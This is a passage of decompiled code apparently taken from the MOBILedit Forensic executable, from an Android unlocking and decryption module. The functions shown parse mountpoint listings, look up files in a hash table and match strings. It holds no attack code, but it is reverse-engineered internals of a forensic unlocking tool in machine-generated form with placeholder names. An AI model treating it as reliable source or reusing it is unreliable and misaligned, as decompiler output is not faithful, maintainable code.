  QHashData *pQVar15;
  longlong *plVar16;
  QByteArray *this;
  undefined8 *puVar17;
  basic_istream<> *pbVar18;
  void *pvVar19;
  char *****pppppcVar20;
  longlong lVar21;
  char ****ppppcVar22;
  undefined8 *****pppppuVar23;
  ulonglong uVar24;
  ulonglong uVar25;
  size_t sVar26;
  longlong *plVar27;
  basic_string<> local_res18 [8];
  longlong *local_res20;
  void *local_260;
  undefined8 uStack_258;
  undefined8 local_250;
  ulonglong uStack_248;
  undefined8 ****local_240;
  undefined8 uStack_238;
  size_t local_230;
  ulonglong local_228;
  longlong local_220;
  longlong lStack_218;
  char ****local_210;
  undefined8 uStack_208;
  longlong local_200;
  ulonglong uStack_1f8;
  longlong local_1f0;
  undefined4 local_1e8;
  undefined8 local_1e0;
  longlong *plStack_1d8;
  char ***local_1d0;
  undefined8 uStack_1c8;
  undefined8 local_1c0;
  ulonglong uStack_1b8;
  undefined1 local_1b0;
  undefined7 uStack_1af;
  undefined8 local_1a0;
  ulonglong uStack_198;
  char ****local_190;
  undefined8 uStack_188;
  longlong local_180;
  ulonglong uStack_178;
  undefined8 local_168;
  longlong *local_160;
  longlong local_158;
  undefined4 local_150;
  undefined8 local_148;
  undefined8 local_140;
  longlong local_138 [3];
  basic_streambuf<> local_120 [8];
  basic_iostream<> local_118 [120];
  basic_ios<> local_a0 [104];
  
  *param_2 = 0;
  param_2[1] = 0;
  param_2[2] = 0;
  bVar7 = false;
  bVar6 = false;
  uStack_238 = 0;
  local_230 = 0;
  local_228 = 0xf;
  local_240 = (undefined8 *****)0x0;
  uStack_258 = 0;
  local_250 = 6;
  uStack_248 = 0xf;
  local_260 = (void *)0x73746e756f6d;
  pQVar13 = (QString *)QString::fromStdString(local_res18);
  pQVar14 = (QListData *)FUN_14059d840(&local_220,pQVar13);
  pQVar15 = FUN_14041af70(param_1,0x20001,pQVar14);
  lVar21 = *(longlong *)pQVar15;
  uVar3 = *(undefined4 *)(pQVar15 + 8);
  if (*(longlong *)(pQVar15 + 0x18) != 0) {
    LOCK();
    piVar1 = (int *)(*(longlong *)(pQVar15 + 0x18) + 8);
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  uVar4 = *(undefined8 *)(pQVar15 + 0x10);
  plVar27 = *(longlong **)(pQVar15 + 0x18);
  local_res20 = plVar27;
  local_158 = lVar21;
  local_150 = uVar3;
  local_148 = uVar4;
  local_140 = plVar27;
  QString::~QString((QString *)&lStack_218);
  FUN_14010aaa0(&local_220);
  QString::~QString((QString *)local_res18);
  if (0xf < uStack_248) {
    pvVar19 = local_260;
    if ((0xfff < uStack_248 + 1) &&
       (pvVar19 = *(void **)((longlong)local_260 + -8),
       0x1f < (ulonglong)((longlong)local_260 + (-8 - (longlong)pvVar19)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar19);
  }
  if (plVar27 != (longlong *)0x0) {
    LOCK();
    *(int *)(plVar27 + 1) = (int)plVar27[1] + 1;
    UNLOCK();
  }
  local_1f0 = lVar21;
  local_1e8 = uVar3;
  local_1e0 = uVar4;
  plStack_1d8 = plVar27;
  plVar16 = FUN_140418d70((longlong)param_1,&local_168);
  local_220 = *plVar16;
  lStack_218 = plVar16[1];
  *plVar16 = 0;
  plVar16[1] = 0;
  this = FUN_140beb000((QByteArray *)local_res18,&local_220,&local_1f0,param_4);
  puVar17 = (undefined8 *)QByteArray::toStdString(this);
  FUN_1404172e0((basic_iostream<> *)local_138,puVar17,3,1);
  if (0xf < uStack_198) {
    pvVar5 = (void *)CONCAT71(uStack_1af,local_1b0);
    pvVar19 = pvVar5;
    if ((0xfff < uStack_198 + 1) &&
       (pvVar19 = *(void **)((longlong)pvVar5 + -8),
       0x1f < (ulonglong)((longlong)pvVar5 + (-8 - (longlong)pvVar19)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar19);
  }
  local_1a0 = 0;
  uStack_198 = 0xf;
  local_1b0 = 0;
  QByteArray::~QByteArray((QByteArray *)local_res18);
  if (local_160 != (longlong *)0x0) {
    LOCK();
    plVar16 = local_160 + 1;
    lVar21 = *plVar16;
    *(int *)plVar16 = (int)*plVar16 + -1;
    UNLOCK();
    if ((int)lVar21 == 1) {
      (**(code **)*local_160)(local_160);
      LOCK();
      piVar1 = (int *)((longlong)local_160 + 0xc);
      iVar2 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar2 == 1) {
        (**(code **)(*local_160 + 8))(local_160);
      }
    }
  }
  bVar11 = std::basic_ios<>::widen
                     ((basic_ios<> *)((longlong)local_138 + (longlong)*(int *)(local_138[0] + 4)),
                      '\n');
  pbVar18 = FUN_1404170c0((basic_istream<> *)local_138,(longlong *)&local_240,(uint)bVar11);
  bVar12 = std::ios_base::operator_bool((ios_base *)(pbVar18 + *(int *)(*(longlong *)pbVar18 + 4)));
  if (bVar12) {
    do {
      uVar9 = local_228;
      sVar26 = local_230;
      ppppuVar8 = local_240;
      pppppuVar23 = &local_240;
      if (0xf < local_228) {
        pppppuVar23 = (undefined8 *****)local_240;
      }
      if ((local_230 == 0) || (pvVar19 = memchr(pppppuVar23,9,local_230), pvVar19 == (void *)0x0)) {
        uVar24 = 0xffffffffffffffff;
      }
      else {
        uVar24 = (longlong)pvVar19 - (longlong)pppppuVar23;
      }
      if (uVar24 != 0xffffffffffffffff) {
        local_260 = (void *)0x0;
        uStack_258 = 0;
        local_250 = 0;
        uStack_248 = 0;
        uVar25 = uVar24;
        if (sVar26 < uVar24) {
          uVar25 = sVar26;
        }
        pppppuVar23 = &local_240;
        if (0xf < uVar9) {
          pppppuVar23 = (undefined8 *****)ppppuVar8;
        }
        FUN_1400ff800(&local_260,pppppuVar23,uVar25);
        uVar24 = uVar24 + 1;
        local_210 = (char ****)0x0;
        uStack_208 = 0;
        local_200 = 0;
        uStack_1f8 = 0;
        if (local_230 < uVar24) {
                    // WARNING: Subroutine does not return
          FUN_140313790();
        }
        sVar26 = 0xffffffffffffffff;
        if (local_230 - uVar24 != 0xffffffffffffffff) {
          sVar26 = local_230 - uVar24;
        }
        pppppuVar23 = &local_240;
        if (0xf < local_228) {
          pppppuVar23 = (undefined8 *****)local_240;
        }
        FUN_1400ff800(&local_210,(void *)((longlong)pppppuVar23 + uVar24),sVar26);
        pppppcVar20 = &local_210;
        if (0xf < uStack_1f8) {
          pppppcVar20 = (char *****)local_210;
        }
        if ((local_200 == 1) && (*(char *)pppppcVar20 == '/')) {
          uStack_1c8 = 0;
          local_1c0 = 0;
          uStack_1b8 = 0xf;
          local_1d0 = (char ***)0x0;
          pppppcVar20 = (char *****)&local_1d0;
          bVar7 = true;
        }
        else {
          local_190 = local_210;
          uStack_188 = uStack_208;
          local_180 = local_200;
          uStack_178 = uStack_1f8;
          local_200 = 0;
          uStack_1f8 = 0xf;
          local_210 = (char ****)((ulonglong)local_210 & 0xffffffffffffff00);
          pppppcVar20 = &local_190;
          bVar6 = true;
        }
        uVar9 = uStack_1f8;
        ppppcVar10 = local_210;
        puVar17 = (undefined8 *)param_2[1];
        if (puVar17 == (undefined8 *)param_2[2]) {
          FUN_140416d10(param_2,puVar17,&local_260,pppppcVar20);
          uVar24 = uStack_248;
        }
        else {
          *puVar17 = local_260;
          puVar17[1] = uStack_258;
          puVar17[2] = local_250;
          puVar17[3] = uStack_248;
          local_260 = (void *)((ulonglong)local_260 & 0xffffffffffffff00);
          ppppcVar22 = pppppcVar20[1];
          puVar17[4] = *pppppcVar20;
          puVar17[5] = ppppcVar22;
          ppppcVar22 = pppppcVar20[3];
          puVar17[6] = pppppcVar20[2];
          puVar17[7] = ppppcVar22;
          pppppcVar20[2] = (char ****)0x0;
          pppppcVar20[3] = (char ****)0xf;
          *(undefined1 *)pppppcVar20 = 0;
          param_2[1] = param_2[1] + 0x40;
          uVar24 = 0xf;
        }
        if ((bVar6) && (bVar6 = false, 0xf < uStack_178)) {
          pppppcVar20 = (char *****)local_190;
          if ((0xfff < uStack_178 + 1) &&
             (pppppcVar20 = (char *****)local_190[-1],
             (char *)0x1f < (char *)((longlong)local_190 + (-8 - (longlong)pppppcVar20)))) {
                    // WARNING: Subroutine does not return
            _invalid_parameter_noinfo_noreturn();
          }
          thunk_FUN_140e3676c(pppppcVar20);
        }
        if (bVar7) {
          bVar7 = false;
          if (0xf < uStack_1b8) {
            ppppcVar22 = (char ****)local_1d0;
            if ((0xfff < uStack_1b8 + 1) &&
               (ppppcVar22 = (char ****)local_1d0[-1],
               0x1f < (ulonglong)((longlong)local_1d0 + (-8 - (longlong)ppppcVar22)))) {
                    // WARNING: Subroutine does not return
              _invalid_parameter_noinfo_noreturn();
            }
            thunk_FUN_140e3676c(ppppcVar22);
            bVar7 = false;
          }
        }
        if (0xf < uVar9) {
          pppppcVar20 = (char *****)ppppcVar10;
          if ((0xfff < uVar9 + 1) &&
             (pppppcVar20 = (char *****)ppppcVar10[-1],
             (char *)0x1f < (char *)((longlong)ppppcVar10 + (-8 - (longlong)pppppcVar20)))) {
                    // WARNING: Subroutine does not return
            _invalid_parameter_noinfo_noreturn();
          }
          thunk_FUN_140e3676c(pppppcVar20);
        }
        if (0xf < uVar24) {
          pvVar19 = local_260;
          if ((0xfff < uVar24 + 1) &&
             (pvVar19 = *(void **)((longlong)local_260 + -8),
             0x1f < (ulonglong)((longlong)local_260 + (-8 - (longlong)pvVar19)))) {
                    // WARNING: Subroutine does not return
            _invalid_parameter_noinfo_noreturn();
          }
          thunk_FUN_140e3676c(pvVar19);
        }
      }
      bVar11 = std::basic_ios<>::widen
                         ((basic_ios<> *)
                          ((longlong)local_138 + (longlong)*(int *)(local_138[0] + 4)),'\n');
      pbVar18 = FUN_1404170c0((basic_istream<> *)local_138,(longlong *)&local_240,(uint)bVar11);
      bVar12 = std::ios_base::operator_bool
                         ((ios_base *)(pbVar18 + *(int *)(*(longlong *)pbVar18 + 4)));
      plVar27 = local_res20;
    } while (bVar12);
  }
  if (*param_2 == param_2[1]) {
    lVar21 = FUN_1400e1f80();
    puVar17 = FUN_140565240(lVar21,&local_res20,2,
                            "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AndroidDecryptRee.cpp"
                            ,0x83);
    QTextStream::operator<<((QTextStream *)*puVar17,"Failed listing mountpoints");
    if (local_res20 != (longlong *)0x0) {
      (**(code **)*local_res20)(local_res20,1);
    }
  }
  *(undefined ***)((longlong)local_138 + (longlong)*(int *)(local_138[0] + 4)) =
       std::basic_stringstream<>::vftable;
  *(int *)((longlong)local_138 + (longlong)*(int *)(local_138[0] + 4) + -4) =
       *(int *)(local_138[0] + 4) + -0x98;
  FUN_140313f90(local_120);
  std::basic_iostream<>::~basic_iostream<>(local_118);
  std::basic_ios<>::~basic_ios<>(local_a0);
  if (plVar27 != (longlong *)0x0) {
    LOCK();
    plVar16 = plVar27 + 1;
    lVar21 = *plVar16;
    *(int *)plVar16 = (int)*plVar16 + -1;
    UNLOCK();
    if ((int)lVar21 == 1) {
      (**(code **)*plVar27)(plVar27);
      LOCK();
      piVar1 = (int *)((longlong)plVar27 + 0xc);
      iVar2 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar2 == 1) {
        (**(code **)(*plVar27 + 8))(plVar27);
      }
    }
  }
  if (0xf < local_228) {
    pppppuVar23 = (undefined8 *****)local_240;
    if ((0xfff < local_228 + 1) &&
       (pppppuVar23 = (undefined8 *****)local_240[-1],
       0x1f < (ulonglong)((longlong)local_240 + (-8 - (longlong)pppppuVar23)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pppppuVar23);
  }
  return param_2;
}


/* [VA: 0x14041af70 | MOBILeditForensic.exe.c:674275] */
QHashData * FUN_14041af70(longlong *param_1,int param_2,QListData *param_3)

{
  QHashData *pQVar1;
  code *pcVar2;
  code *this;
  bool bVar3;
  int iVar4;
  uint uVar5;
  QHashData *pQVar6;
  longlong *plVar7;
  code **ppcVar8;
  longlong lVar9;
  longlong lVar10;
  longlong lVar11;
  longlong lVar12;
  QHashData *local_res8 [2];
  Data *local_res18 [2];
  QListData local_a0 [8];
  int local_98;
  QListData local_90 [8];
  code *local_88 [4];
  undefined8 local_68 [6];
  
  lVar12 = 0;
  uVar5 = 0;
  FUN_140109840(local_a0,param_3);
  lVar9 = *(longlong *)(*param_1 + 0x10);
  lVar11 = lVar12;
  if (lVar9 == 0) {
LAB_14041b002:
    lVar11 = lVar12;
  }
  else {
    do {
      if ((*(int *)(lVar9 + 0x18) < param_2) ||
         ((*(int *)(lVar9 + 0x18) <= param_2 &&
          (bVar3 = FUN_1405967b0((QListData *)(lVar9 + 0x20),local_a0), bVar3)))) {
        lVar10 = *(longlong *)(lVar9 + 0x10);
      }
      else {
        lVar10 = *(longlong *)(lVar9 + 8);
        lVar11 = lVar9;
      }
      lVar9 = lVar10;
    } while (lVar10 != 0);
    if (((lVar11 == 0) || (param_2 < *(int *)(lVar11 + 0x18))) ||
       ((param_2 <= *(int *)(lVar11 + 0x18) &&
        (bVar3 = FUN_1405967b0(local_a0,(QListData *)(lVar11 + 0x20)), bVar3)))) goto LAB_14041b002;
  }
  FUN_14010aaa0((undefined8 *)local_a0);
  if (lVar11 == 0) {
    local_res18[0] = (Data *)shared_null_exref;
    FUN_140419f10(param_1,param_2,param_3,0,(QListData *)local_res18);
    if (*(int *)local_res18[0] == 0) {
LAB_14041b064:
      FUN_14015be10(local_res18,local_res18[0]);
    }
    else if (*(int *)local_res18[0] != -1) {
      LOCK();
      iVar4 = *(int *)local_res18[0];
      *(int *)local_res18[0] = *(int *)local_res18[0] + -1;
      UNLOCK();
      if (iVar4 == 1) goto LAB_14041b064;
    }
  }
  this = shared_null_exref;
  local_88[0] = shared_null_exref;
  local_98 = param_2;
  FUN_140109840(local_90,param_3);
  lVar9 = *(longlong *)(*param_1 + 0x10);
  iVar4 = local_98;
  if (lVar9 == 0) {
LAB_14041b108:
    ppcVar8 = local_88;
  }
  else {
    do {
      if ((*(int *)(lVar9 + 0x18) < iVar4) ||
         ((*(int *)(lVar9 + 0x18) <= iVar4 &&
          (bVar3 = FUN_1405967b0((QListData *)(lVar9 + 0x20),local_90), iVar4 = local_98, bVar3))))
      {
        lVar11 = *(longlong *)(lVar9 + 0x10);
      }
      else {
        lVar11 = *(longlong *)(lVar9 + 8);
        lVar12 = lVar9;
      }
      lVar9 = lVar11;
    } while (lVar11 != 0);
    if (((lVar12 == 0) || (iVar4 < *(int *)(lVar12 + 0x18))) ||
       ((iVar4 <= *(int *)(lVar12 + 0x18) &&
        (bVar3 = FUN_1405967b0(local_90,(QListData *)(lVar12 + 0x20)), bVar3)))) goto LAB_14041b108;
    ppcVar8 = (code **)(lVar12 + 0x28);
  }
  local_res8[0] = (QHashData *)*ppcVar8;
  if (1 < *(int *)(local_res8[0] + 0x10) + 1U) {
    LOCK();
    *(int *)(local_res8[0] + 0x10) = *(int *)(local_res8[0] + 0x10) + 1;
    UNLOCK();
  }
  pQVar6 = local_res8[0];
  if ((((byte)local_res8[0][0x28] & 1) == 0) && (1 < *(uint *)(local_res8[0] + 0x10))) {
    pQVar6 = QHashData::detach_helper(local_res8[0],FUN_140418430,FUN_1403edd10,0x38,8);
    if (*(int *)(local_res8[0] + 0x10) == 0) {
LAB_14041b189:
      QHashData::free_helper(local_res8[0],FUN_1403edd10);
    }
    else if (*(int *)(local_res8[0] + 0x10) != -1) {
      LOCK();
      pQVar1 = local_res8[0] + 0x10;
      iVar4 = *(int *)pQVar1;
      *(int *)pQVar1 = *(int *)pQVar1 + -1;
      UNLOCK();
      if (iVar4 == 1) goto LAB_14041b189;
    }
  }
  local_res8[0] = pQVar6;
  FUN_14010aaa0((undefined8 *)local_90);
  if (*(int *)(this + 0x10) != 0) {
    if (*(int *)(this + 0x10) == -1) goto LAB_14041b1da;
    LOCK();
    pcVar2 = this + 0x10;
    iVar4 = *(int *)pcVar2;
    *(int *)pcVar2 = *(int *)pcVar2 + -1;
    UNLOCK();
    if (iVar4 != 1) goto LAB_14041b1da;
  }
  QHashData::free_helper((QHashData *)this,FUN_1403edd10);
LAB_14041b1da:
  if (*(int *)(local_res8[0] + 0x20) != 0) {
    uVar5 = qHash((QString *)(param_3 + 8),*(uint *)(local_res8[0] + 0x24));
  }
  plVar7 = FUN_140418c50((longlong *)local_res8,(QString *)(param_3 + 8),uVar5);
  if ((QHashData *)*plVar7 == local_res8[0]) {
    QString::QString((QString *)local_res18,"File does not exist");
    FUN_140103940(local_68,(QString *)local_res18,2);
                    // WARNING: Subroutine does not return
    _CxxThrowException(local_68,(ThrowInfo *)&DAT_1434a1fe0);
  }
  pQVar6 = (QHashData *)*plVar7 + 0x18;
  if (*(int *)(local_res8[0] + 0x10) != 0) {
    if (*(int *)(local_res8[0] + 0x10) == -1) {
      return pQVar6;
    }
    LOCK();
    pQVar1 = local_res8[0] + 0x10;
    iVar4 = *(int *)pQVar1;
    *(int *)pQVar1 = *(int *)pQVar1 + -1;
    UNLOCK();
    if (iVar4 != 1) {
      return pQVar6;
    }
  }
  QHashData::free_helper(local_res8[0],FUN_1403edd10);
  return pQVar6;
}


/* [VA: 0x14041b2b0 | MOBILeditForensic.exe.c:674435] */
undefined8 *
FUN_14041b2b0(longlong *param_1,undefined8 *param_2,undefined8 *param_3,undefined8 param_4)

{
  undefined1 *puVar1;
  ulonglong uVar2;
  size_t sVar3;
  void *pvVar4;
  ulonglong *puVar5;
  undefined8 *****pppppuVar6;
  int iVar7;
  undefined1 *puVar8;
  undefined8 ****ppppuVar9;
  void **ppvVar10;
  undefined8 *puVar11;
  ulonglong *puVar12;
  void *pvVar13;
  ulonglong *puVar14;
  undefined8 *puVar15;
  undefined8 *****pppppuVar16;
  ulonglong uVar17;
  bool bVar18;
  undefined8 ****local_f8;
  undefined8 uStack_f0;
  ulonglong local_e8;
  ulonglong local_e0;
  void *local_d8;
  void *local_d0;
  void *local_c8;
  void *local_c0;
  void *pvStack_b8;
  void *local_b0;
  void *pvStack_a8;
  void *local_a0;
  void *pvStack_98;
  void *local_90;
  void *pvStack_88;
  void *local_80;
  void *pvStack_78;
  void *local_70;
  void *pvStack_68;
  ulonglong *local_60;
  ulonglong *local_58;
  longlong local_50;
  
  pvStack_98 = (void *)0x0;
  local_90 = (void *)0x0;
  local_d8 = (void *)0xf;
  pvStack_88 = (void *)0xf;
  local_a0 = (void *)0x0;
  pvStack_b8 = (void *)0x0;
  local_b0 = (void *)0x0;
  local_d0 = (void *)0xf;
  pvStack_a8 = (void *)0xf;
  local_c0 = (void *)0x0;
  pvStack_78 = (void *)0x0;
  local_70 = (void *)0x0;
  local_c8 = (void *)0xf;
  pvStack_68 = (void *)0xf;
  local_80 = (void *)0x0;
  FUN_14041a850(param_1,(longlong *)&local_60,param_3,param_4);
  puVar5 = local_58;
  pvVar13 = (void *)0x0;
  pvVar4 = (void *)0x0;
  puVar14 = local_60;
  do {
    if (puVar14 == puVar5) {
      if (local_60 != (ulonglong *)0x0) {
        FUN_140416c20(local_60,local_58);
        puVar14 = local_60;
        if ((0xfff < (local_50 - (longlong)local_60 & 0xffffffffffffffc0U)) &&
           (puVar14 = (ulonglong *)local_60[-1],
           0x1f < (ulonglong)((longlong)local_60 + (-8 - (longlong)puVar14)))) {
                    // WARNING: Subroutine does not return
          _invalid_parameter_noinfo_noreturn();
        }
        thunk_FUN_140e3676c(puVar14);
      }
      if (pvVar4 == (void *)0x0) {
        ppvVar10 = &local_c0;
        if (pvVar13 == (void *)0x0) {
          ppvVar10 = &local_80;
        }
      }
      else {
        ppvVar10 = &local_a0;
      }
      FUN_140293c50(param_2,ppvVar10);
      if ((void *)0xf < pvStack_68) {
        pvVar13 = local_80;
        if ((0xfff < (longlong)pvStack_68 + 1U) &&
           (pvVar13 = *(void **)((longlong)local_80 + -8),
           0x1f < (ulonglong)((longlong)local_80 + (-8 - (longlong)pvVar13)))) {
                    // WARNING: Subroutine does not return
          _invalid_parameter_noinfo_noreturn();
        }
        thunk_FUN_140e3676c(pvVar13);
      }
      if ((void *)0xf < pvStack_a8) {
        pvVar13 = local_c0;
        if ((0xfff < (longlong)pvStack_a8 + 1U) &&
           (pvVar13 = *(void **)((longlong)local_c0 + -8),
           0x1f < (ulonglong)((longlong)local_c0 + (-8 - (longlong)pvVar13)))) {
                    // WARNING: Subroutine does not return
          _invalid_parameter_noinfo_noreturn();
        }
        thunk_FUN_140e3676c(pvVar13);
      }
      if ((void *)0xf < pvStack_88) {
        pvVar13 = local_a0;
        if ((0xfff < (longlong)pvStack_88 + 1U) &&
           (pvVar13 = *(void **)((longlong)local_a0 + -8),
           0x1f < (ulonglong)((longlong)local_a0 + (-8 - (longlong)pvVar13)))) {
                    // WARNING: Subroutine does not return
          _invalid_parameter_noinfo_noreturn();
        }
        thunk_FUN_140e3676c(pvVar13);
      }
      return param_2;
    }
    uVar2 = param_3[3];
    puVar15 = param_3;
    if (0xf < uVar2) {
      puVar15 = (undefined8 *)*param_3;
    }
    sVar3 = param_3[2];
    puVar12 = puVar14;
    if (0xf < puVar14[3]) {
      puVar12 = (ulonglong *)*puVar14;
    }
    if ((sVar3 <= puVar14[2]) && (iVar7 = memcmp(puVar12,puVar15,sVar3), iVar7 == 0)) {
      if (0x7fffffffffffffff - sVar3 < 2) {
                    // WARNING: Subroutine does not return
        FUN_1400e7ad0();
      }
      puVar15 = param_3;
      if (0xf < uVar2) {
        puVar15 = (undefined8 *)*param_3;
      }
      local_f8 = (undefined8 *****)0x0;
      uStack_f0 = 0;
      local_e8 = 0;
      local_e0 = 0;
      uVar2 = sVar3 + 2;
      uVar17 = 0xf;
      pppppuVar16 = &local_f8;
      if (0xf < uVar2) {
        uVar17 = uVar2 | 0xf;
        if (uVar17 < 0x8000000000000000) {
          if (uVar17 < 0x16) {
            uVar17 = 0x16;
          }
          puVar1 = (undefined1 *)(uVar17 + 1);
          if (puVar1 == (undefined1 *)0x0) {
            pppppuVar16 = (undefined8 *****)0x0;
            local_f8 = pppppuVar16;
          }
          else {
            if ((undefined1 *)0xfff < puVar1) {
              puVar8 = (undefined1 *)(uVar17 + 0x28);
              if (puVar8 <= puVar1) {
                    // WARNING: Subroutine does not return
                FUN_1400eab20();
              }
              goto LAB_14041b427;
            }
            pppppuVar16 = (undefined8 *****)FUN_140e361a4((size_t)puVar1);
            local_f8 = pppppuVar16;
          }
        }
        else {
          uVar17 = 0x7fffffffffffffff;
          puVar8 = &DAT_8000000000000027;
LAB_14041b427:
          ppppuVar9 = (undefined8 ****)FUN_140e361a4((size_t)puVar8);
          if (ppppuVar9 == (undefined8 ****)0x0) goto LAB_14041b9c1;
          pppppuVar16 = (undefined8 *****)((longlong)ppppuVar9 + 0x27U & 0xffffffffffffffe0);
          pppppuVar16[-1] = ppppuVar9;
          local_f8 = pppppuVar16;
        }
      }
      local_e8 = uVar2;
      local_e0 = uVar17;
      memcpy(pppppuVar16,puVar15,sVar3);
      *(undefined2 *)((longlong)pppppuVar16 + sVar3) = 0x2820;
      *(undefined1 *)((longlong)pppppuVar16 + uVar2) = 0;
      uVar2 = local_e0;
      ppppuVar9 = local_f8;
      pppppuVar16 = &local_f8;
      if (0xf < local_e0) {
        pppppuVar16 = (undefined8 *****)local_f8;
      }
      puVar12 = puVar14;
      if (0xf < puVar14[3]) {
        puVar12 = (ulonglong *)*puVar14;
      }
      if (puVar14[2] < local_e8) {
        bVar18 = false;
      }
      else {
        iVar7 = memcmp(puVar12,pppppuVar16,local_e8);
        bVar18 = iVar7 == 0;
      }
      if (0xf < uVar2) {
        pppppuVar16 = (undefined8 *****)ppppuVar9;
        if ((0xfff < uVar2 + 1) &&
           (pppppuVar16 = (undefined8 *****)ppppuVar9[-1],
           0x1f < (ulonglong)((longlong)ppppuVar9 + (-8 - (longlong)pppppuVar16)))) {
LAB_14041b9c1:
                    // WARNING: Subroutine does not return
          _invalid_parameter_noinfo_noreturn();
        }
        thunk_FUN_140e3676c(pppppuVar16);
      }
      if (bVar18) {
        ppvVar10 = (void **)FUN_14041bb10(param_1,&local_f8,puVar14 + 4,param_4);
        if (&local_a0 != ppvVar10) {
          if ((void *)0xf < local_d8) {
            pvVar13 = local_a0;
            if ((0xfff < (longlong)local_d8 + 1U) &&
               (pvVar13 = *(void **)((longlong)local_a0 + -8),
               0x1f < (ulonglong)((longlong)local_a0 + (-8 - (longlong)pvVar13))))
            goto LAB_14041b9c8;
            thunk_FUN_140e3676c(pvVar13);
          }
          local_a0 = *ppvVar10;
          pvStack_98 = ppvVar10[1];
          local_90 = ppvVar10[2];
          local_d8 = ppvVar10[3];
          ppvVar10[2] = (void *)0x0;
          ppvVar10[3] = (void *)0xf;
          *(undefined1 *)ppvVar10 = 0;
          pvStack_88 = local_d8;
        }
        if (0xf < local_e0) {
          pppppuVar16 = (undefined8 *****)local_f8;
          if ((0xfff < local_e0 + 1) &&
             (pppppuVar16 = (undefined8 *****)local_f8[-1],
             0x1f < (ulonglong)((longlong)local_f8 + (-8 - (longlong)pppppuVar16)))) {
LAB_14041b9c8:
                    // WARNING: Subroutine does not return
            _invalid_parameter_noinfo_noreturn();
          }
          thunk_FUN_140e3676c(pppppuVar16);
        }
      }
      else {
        sVar3 = param_3[2];
        if (0x7fffffffffffffff - sVar3 < 4) {
                    // WARNING: Subroutine does not return
          FUN_1400e7ad0();
        }
        puVar15 = param_3;
        if (0xf < (ulonglong)param_3[3]) {
          puVar15 = (undefined8 *)*param_3;
        }
        local_f8 = (undefined8 *****)0x0;
        uStack_f0 = 0;
        local_e8 = 0;
        local_e0 = 0;
        uVar2 = sVar3 + 4;
        uVar17 = 0xf;
        pppppuVar16 = &local_f8;
        pppppuVar6 = (undefined8 *****)local_f8;
        if (0xf < uVar2) {
          uVar17 = uVar2 | 0xf;
          if (uVar17 < 0x8000000000000000) {
            if (uVar17 < 0x16) {
              uVar17 = 0x16;
            }
            puVar1 = (undefined1 *)(uVar17 + 1);
            pppppuVar16 = (undefined8 *****)0x0;
            pppppuVar6 = (undefined8 *****)0x0;
            if (puVar1 != (undefined1 *)0x0) {
              if ((undefined1 *)0xfff < puVar1) {
                puVar8 = (undefined1 *)(uVar17 + 0x28);
                if (puVar8 <= puVar1) {
                    // WARNING: Subroutine does not return
                  FUN_1400eab20();
                }
                goto LAB_14041b661;
              }
              pppppuVar16 = (undefined8 *****)FUN_140e361a4((size_t)puVar1);
              pppppuVar6 = pppppuVar16;
            }
          }
          else {
            uVar17 = 0x7fffffffffffffff;
            puVar8 = &DAT_8000000000000027;
LAB_14041b661:
            ppppuVar9 = (undefined8 ****)FUN_140e361a4((size_t)puVar8);
            if (ppppuVar9 == (undefined8 ****)0x0) goto LAB_14041b9cf;
            pppppuVar16 = (undefined8 *****)((longlong)ppppuVar9 + 0x27U & 0xffffffffffffffe0);
            pppppuVar16[-1] = ppppuVar9;
            pppppuVar6 = pppppuVar16;
          }
        }
        local_f8 = pppppuVar6;
        local_e8 = uVar2;
        local_e0 = uVar17;
        memcpy(pppppuVar16,puVar15,sVar3);
        *(undefined4 *)((longlong)pppppuVar16 + sVar3) = 0x2820615f;
        *(undefined1 *)((longlong)pppppuVar16 + uVar2) = 0;
        uVar2 = local_e0;
        ppppuVar9 = local_f8;
        pppppuVar16 = &local_f8;
        if (0xf < local_e0) {
          pppppuVar16 = (undefined8 *****)local_f8;
        }
        puVar12 = puVar14;
        if (0xf < puVar14[3]) {
          puVar12 = (ulonglong *)*puVar14;
        }
        if (puVar14[2] < local_e8) {
          bVar18 = false;
        }
        else {
          iVar7 = memcmp(puVar12,pppppuVar16,local_e8);
          bVar18 = iVar7 == 0;
        }
        if (0xf < uVar2) {
          pppppuVar16 = (undefined8 *****)ppppuVar9;
          if ((0xfff < uVar2 + 1) &&
             (pppppuVar16 = (undefined8 *****)ppppuVar9[-1],
             0x1f < (ulonglong)((longlong)ppppuVar9 + (-8 - (longlong)pppppuVar16)))) {
LAB_14041b9cf:
                    // WARNING: Subroutine does not return
            _invalid_parameter_noinfo_noreturn();
          }
          thunk_FUN_140e3676c(pppppuVar16);
        }
        if (bVar18) {
          ppvVar10 = (void **)FUN_14041bb10(param_1,&local_f8,puVar14 + 4,param_4);
          if (&local_c0 != ppvVar10) {
            if ((void *)0xf < local_d0) {
              pvVar13 = local_c0;
              if ((0xfff < (longlong)local_d0 + 1U) &&
                 (pvVar13 = *(void **)((longlong)local_c0 + -8),
                 0x1f < (ulonglong)((longlong)local_c0 + (-8 - (longlong)pvVar13))))
              goto LAB_14041b9d6;
              thunk_FUN_140e3676c(pvVar13);
            }
            local_c0 = *ppvVar10;
            pvStack_b8 = ppvVar10[1];
            local_b0 = ppvVar10[2];
            local_d0 = ppvVar10[3];
            ppvVar10[2] = (void *)0x0;
            ppvVar10[3] = (void *)0xf;
            *(undefined1 *)ppvVar10 = 0;
            pvStack_a8 = local_d0;
          }
          if (0xf < local_e0) {
            pppppuVar16 = (undefined8 *****)local_f8;
            if ((0xfff < local_e0 + 1) &&
               (pppppuVar16 = (undefined8 *****)local_f8[-1],
               0x1f < (ulonglong)((longlong)local_f8 + (-8 - (longlong)pppppuVar16)))) {
LAB_14041b9d6:
                    // WARNING: Subroutine does not return
              _invalid_parameter_noinfo_noreturn();
            }
            thunk_FUN_140e3676c(pppppuVar16);
          }
        }
        else {
          puVar11 = FUN_1403878f0(&local_f8,param_3,&DAT_141ced3c4);
          puVar15 = puVar11;
          if (0xf < (ulonglong)puVar11[3]) {
            puVar15 = (undefined8 *)*puVar11;
          }
          puVar12 = puVar14;
          if (0xf < puVar14[3]) {
